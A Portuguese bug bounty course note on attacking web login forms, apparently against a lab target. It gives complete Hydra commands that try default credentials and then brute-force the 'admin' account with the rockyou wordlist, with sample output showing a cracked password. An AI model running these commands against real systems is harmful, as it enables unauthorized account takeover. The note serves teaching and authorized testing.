---
tipo: curso
notion_id: 1c3b843c69aa81e2aaeed598f060197b
fonte_url: https://app.notion.com/p/1c3b843c69aa81e2aaeed598f060197b
titulo_original: Login Form Attacks
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Login Brute Forcing
- Login Brute Notes
tags_originais:
- Web Forms Brute Forcing
ultima_edicao_origem: '2025-03-27T17:41:19.110Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Login Brute Forcing/Login Brute Notes/Login Form Attacks 1c3b843c69aa81e2aaeed598f060197b.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: aula
curso: Bug Bounty Course
modulo: Login Brute Forcing
---
# Login Form Attacks

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Login Brute Forcing|Bug Bounty Course]]

Tags: Web Forms Brute Forcing
Página: 7

### Ataques ao Formulário de Login com Credenciais Padrão e Força Bruta

Quando não temos informações sobre os nomes de usuário ou senhas existentes, uma abordagem prática é usar credenciais padrão e, se necessário, realizar um ataque de força bruta com uma lista de senhas.

### 1. **Testando Credenciais Padrão**

Vamos usar a lista de credenciais padrão `ftp-betterdefaultpasslist.txt` para verificar se alguma dessas credenciais padrão pode ser usada para acessar a aplicação web.

**Comando Hydra para Credenciais Padrão:**

```bash
hydra -C /opt/useful/SecLists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt 178.35.49.134 -s 32901 http-post-form "/login.php:username=^USER^&password=^PASS^:F=<form name='login'"
```

**Saída Esperada:**

```
Hydra v9.1 (c) d020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

[DATA] max 16 tasks per 1 server, overall 16 tasks, 66 login tries, ~5 tries per task
[DATA] attacking http-post-form://178.35.49.134:32901/login.php:username=^USER^&password=^PASS^:F=<form name='login'
1 of 1 target completed, 0 valid password found
```

Neste caso, não conseguimos identificar credenciais válidas usando as credenciais padrão, mas o teste foi rápido e nos ajudou a descartar essa possibilidade.

### 2. **Força Bruta com Palavra-Passe**

Como o ataque com credenciais padrão não foi bem-sucedido, podemos tentar um ataque de força bruta com uma lista de senhas, usando um nome de usuário conhecido, como `admin`.

**Comando Hydra para Força Bruta com Palavra-Passe:**

```bash
hydra -l admin -P /opt/useful/SecLists/Passwords/Leaked-Databases/rockyou.txt -f 178.35.49.134 -s 32901 http-post-form "/login.php:username=^USER^&password=^PASS^:F=<form name='login'"
```

**Saída Esperada:**

```
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344398 login tries (l:1/p:14344398), ~896525 tries per task
[DATA] attacking http-post-form://178.35.49.134:32901/login.php:username=^USER^&password=^PASS^:F=<form name='login'

[PORT][http-post-form] host: 178.35.49.134   login: admin   password: password123
[STATUS] attack finished for 178.35.49.134 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

Neste caso, conseguimos encontrar um par de credenciais válidas: `admin:password123`. Agora, você pode tentar essas credenciais para acessar a aplicação web:

![[99 - Anexos/GDS Defence/attachments/862fbfaa-91ef-43e8-9c22-e6238ffaa27d/Untitled.png]]

**URL de Login:**

Se você encontrar outras credenciais válidas ou tiver outros cenários a testar, basta ajustar os parâmetros conforme necessário.
